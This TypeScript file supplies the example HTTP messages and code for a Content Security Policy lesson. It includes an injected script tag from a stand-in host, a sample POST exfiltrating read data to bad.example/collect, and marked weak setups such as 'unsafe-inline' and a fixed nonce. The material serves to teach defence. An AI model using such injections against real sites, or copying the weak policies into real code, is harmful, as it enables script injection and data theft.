import type { MessageCode, StepLinks } from "../../types";

/**
 * Language-free parts of the Content Security Policy module text: each step's terms and message, the
 * code of every message, and code used in worked examples. SERVER ONLY (see ../../text.ts).
 * Source: docs/modules/content-security-policy.md (approved 2026-12-08).
 *
 * The values are illustrative, and the bad script is harmless: at most it shows a message. Example
 * lines stay under about 36 characters, so they fit the panel.
 */

const http = (...lines: string[]): MessageCode => ({ language: "http", lines });
const text = (...lines: string[]): MessageCode => ({ language: "text", lines });

const APP = '<script src="/app.js"></script>';
const CHAT = '<script src="https://helper.example/chat.js"></script>';
const BAD = '<script src="https://bad.example/x.js"></script>';
/** A script tag with something more, such as a nonce. */
const marked = (tag: string, mark: string) => tag.replace("<script ", `<script ${mark} `);

const get = (host: string, path: string) => http(`GET ${path} HTTP/1.1`, `Host: ${host}`);
const script = (...body: string[]) =>
  http("HTTP/1.1 200 OK", "Content-Type: text/javascript", "", ...body);
/** The lamp's page, with a policy (header lines). */
const page = (policy: readonly string[], ...body: string[]) =>
  http("HTTP/1.1 200 OK", "Content-Type: text/html", ...policy, "", ...body);

const LIST = ["Content-Security-Policy:", "  script-src 'self' https://helper.example"];
const strict = (source: string) => [
  "Content-Security-Policy:",
  `  script-src ${source};`,
  "  object-src 'none'; base-uri 'none'",
];
const withNonce = (nonce: string) => [
  marked(APP, `nonce="${nonce}"`),
  marked(CHAT, `nonce="${nonce}"`),
  BAD,
];

export const messages: Readonly<Record<string, MessageCode>> = {
  // The scripts and the sites
  "page-request": get("shop.example", "/lamp"),
  "chat-request": get("helper.example", "/chat.js"),
  "chat-script": script("// opens a chat box"),
  "bad-request": get("bad.example", "/x.js"),
  "bad-script": script("alert('Hello!');"),
  // Step 1: everyone gets in
  "page-open": page([], APP, CHAT, "", "<!-- a review -->", BAD),
  // Step 2: the list
  "page-list": page(LIST, APP, CHAT, "", "<!-- a review -->", BAD),
  // Step 3: more than scripts
  "stolen-data": text("POST https://bad.example/collect", "", "(what the script read)"),
  "picture-request": get("helper.example", "/lamp.jpg"),
  picture: http("HTTP/1.1 200 OK", "Content-Type: image/jpeg"),
  // Step 4: addresses aren't enough
  "page-upload": page(
    LIST,
    APP,
    CHAT,
    "",
    "<!-- a review -->",
    '<script src="https://helper.example/uploads/x.js"></script>',
  ),
  "upload-request": get("helper.example", "/uploads/x.js"),
  "upload-script": script("alert('Hello!');"),
  // Steps 5 and 6: nonce and strict-dynamic
  "page-nonce": page(strict("'nonce-4Xb2…'"), ...withNonce("4Xb2…")),
  "page-nonce-next": page(strict("'nonce-9Km7…'"), ...withNonce("9Km7…")),
  "wants-more": text("(chat.js adds a script to the page)", "https://helper.example/more.js"),
  "page-dynamic": page(strict("'nonce-4Xb2…' 'strict-dynamic'"), ...withNonce("4Xb2…")),
  "more-request": get("helper.example", "/more.js"),
  "more-script": script("// the rest of the chat box"),
  // Step 7: try it first
  "page-report": page(
    [
      'Reporting-Endpoints: csp="/reports"',
      "Content-Security-Policy-Report-Only:",
      "  script-src 'nonce-4Xb2…'; report-to csp; report-uri /reports",
    ],
    marked(APP, 'nonce="4Xb2…"'),
    CHAT,
  ),
  report: http(
    "POST /reports HTTP/1.1",
    "Host: shop.example",
    "",
    "blocked: https://helper.example/chat.js",
    "by: script-src",
    "disposition: report",
  ),
  // Step 8: in a Next.js app
  "page-hash": page(
    strict("'sha256-V9k1…' 'strict-dynamic'"),
    marked(APP, 'integrity="sha256-V9k1…"'),
    BAD,
  ),
  // Scenario: the quick fix
  "page-inline-chat": page(LIST, APP, CHAT, "<script>startChat()</script>"),
  "page-unsafe": page(
    [
      "Content-Security-Policy:",
      "  script-src 'self' 'unsafe-inline'",
      "    https://helper.example",
    ],
    APP,
    CHAT,
    "<script>startChat()</script>",
    "",
    "<!-- a review -->",
    "<script>alert('Hello!')</script>",
  ),
  // Scenario: the wristband that never changed
  "page-copied": page(
    strict("'nonce-4Xb2…'"),
    marked(APP, 'nonce="4Xb2…"'),
    "",
    "<!-- a review -->",
    marked(BAD, 'nonce="4Xb2…"'),
  ),
};

/** Code in the worked examples (the same in every language). */
export const exampleCode = {
  everyone: [
    '<script src="/app.js"></script>',
    "<script src=",
    '  "https://helper.example/chat.js">',
    "</script>",
    "",
    '<!-- from a "review" -->',
    "<script src=",
    '  "https://bad.example/x.js">',
    "</script>",
  ],
  theList: ["Content-Security-Policy:", "  script-src 'self'", "    https://helper.example"],
  moreThanScripts: [
    "Content-Security-Policy:",
    "  default-src 'self';",
    "  img-src 'self'",
    "    https://helper.example;",
    "  connect-src 'self';",
    "  object-src 'none';",
    "  base-uri 'none'",
  ],
  addresses: [
    "script-src 'self'",
    "  https://helper.example",
    "",
    "✓ helper.example/chat.js",
    "✓ helper.example/uploads/x.js",
    "✗ bad.example/x.js",
  ],
  wristband: [
    "HTTP/1.1 200 OK",
    "Content-Security-Policy:",
    "  script-src 'nonce-4Xb2…';",
    "  object-src 'none';",
    "  base-uri 'none'",
    "",
    '<script nonce="4Xb2…"',
    '  src="/app.js"></script>',
  ],
  bringGuests: [
    "Content-Security-Policy:",
    "  script-src 'nonce-4Xb2…'",
    "    'strict-dynamic';",
    "  object-src 'none';",
    "  base-uri 'none'",
  ],
  tryFirst: [
    'Reporting-Endpoints: csp="/reports"',
    "Content-Security-Policy-Report-Only:",
    "  script-src 'nonce-4Xb2…';",
    "  report-to csp;",
    "  report-uri /reports",
  ],
  quickFix: [
    "✗ script-src 'self' 'unsafe-inline'",
    "",
    "✓ script-src 'nonce-4Xb2…'",
    '  <script nonce="4Xb2…">',
    "    startChat()",
    "  </script>",
  ],
  sameWord: [
    '✗ const nonce = "4Xb2…";',
    "",
    "✓ const nonce = crypto",
    "    .randomBytes(16)",
    '    .toString("base64");',
  ],
} as const;

/** Which mark for which page (step 8); the words are translated. */
export const marks = (perVisit: string, readyMade: string) => [
  `${perVisit} → nonce`,
  `${readyMade} → hash`,
  "",
  "script-src 'sha256-V9k1…'",
  "  'strict-dynamic'",
];

export const steps: Readonly<Record<string, StepLinks>> = {
  // Main path
  everyone: { terms: ["csp", "injected-script"], message: "page-open" },
  "the-list": { terms: ["directive", "inline-script"], message: "page-list" },
  "more-than-scripts": { terms: ["fetch-directive"], message: "stolen-data" },
  addresses: { terms: ["allowlist", "strict-csp"], message: "page-upload" },
  wristband: { terms: ["nonce"], message: "page-nonce" },
  "bring-guests": { terms: ["strict-dynamic"], message: "page-dynamic" },
  "try-first": { terms: ["report-only-mode", "violation-report"], message: "page-report" },
  "next-app": { terms: ["hash", "sri"], message: "page-hash" },
  // Scenario: the quick fix
  "just-make-it-work": { terms: ["inline-script", "nonce"], message: "page-unsafe" },
  // Scenario: the wristband that never changed
  "same-word": { terms: ["nonce", "hash"], message: "page-copied" },
};
